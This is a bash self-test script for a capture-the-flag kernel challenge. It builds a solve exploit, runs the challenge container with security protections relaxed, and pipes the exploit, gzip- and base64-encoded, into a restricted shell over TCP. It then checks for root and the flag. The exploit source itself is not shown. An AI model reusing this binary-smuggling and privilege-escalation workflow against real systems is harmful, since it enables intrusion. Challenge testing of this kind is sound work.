#!/bin/bash
# End-to-end deploy test: build the exploit, build + run the deploy image behind
# pwn.red/jail, drive the restricted shell over TCP, assert it roots and reads
# the baked flag. The flag is the one baked into the image (challenge.yaml / ./flag).
set -uo pipefail
cd "$(dirname "$0")/.."           # source/
IMG=sandwich-kbuild; PORT=13337; NAME=sandwich-selftest
L="$(mktemp -d)"; trap 'docker rm -f $NAME >/dev/null 2>&1; kill ${SOCAT:-0} 2>/dev/null; rm -rf "$L"' EXIT
docker rm -f $NAME >/dev/null 2>&1 || true

FLAG="$(grep -oE 'EPFL\{[^"}]*\}' ../challenge.yaml | grep -v 'EPFL{test}' | head -1)"
[ -n "$FLAG" ] || FLAG='EPFL{selftest}'

echo "[selftest] build exploit"
docker run --rm -v "$PWD":/work -v "$L":/out -w /work $IMG \
	gcc -static -O2 -Wall -I common -I solve solve/exploit.c -o /out/exploit
[ -x "$L/exploit" ] || { echo "SELFTEST: FAIL (exploit build)"; exit 1; }

echo "[selftest] build + run deploy image (baked flag)"
bash build/build-deploy.sh
docker run -d --rm --name $NAME -p $PORT:5000 \
	--cap-drop all --cap-add chown --cap-add setuid --cap-add setgid --cap-add sys_admin --cap-add mknod \
	--security-opt apparmor=unconfined --security-opt seccomp=unconfined --security-opt systempaths=unconfined \
	sandwich-deploy >/dev/null
for i in $(seq 1 30); do
	bash -c "exec 3<>/dev/tcp/127.0.0.1/$PORT" 2>/dev/null && break
	sleep 1
done

echo "[selftest] drive the restricted shell, poll for root"
{
	sleep 2; printf '\n\n\n'; echo ': go'; sleep 1
	echo "base64 -d > /tmp/x.gz <<'E'"
	gzip -c "$L/exploit" | base64
	echo "E"
	echo "gunzip -c /tmp/x.gz > /tmp/e; chmod +x /tmp/e; /tmp/e"
	sleep 300
} | timeout 320 socat - TCP:127.0.0.1:$PORT > "$L/out.log" 2>&1 &
SOCAT=$!

for i in $(seq 1 300); do
	grep -qa "GATE=root" "$L/out.log" 2>/dev/null && break
	kill -0 "$SOCAT" 2>/dev/null || break
	sleep 1
done
kill "$SOCAT" 2>/dev/null || true
cp "$L/out.log" build/out/selftest_out.log 2>/dev/null || true

echo "=== server output (markers) ==="
grep -aE '\[\*\]|GATE=|FLAG|coprocessor' "$L/out.log" | head
if grep -qa "GATE=root" "$L/out.log" && grep -qaF "$FLAG" "$L/out.log"; then
	echo "SELFTEST: PASS"
else
	echo "SELFTEST: FAIL"; tail -15 "$L/out.log"; exit 1
fi
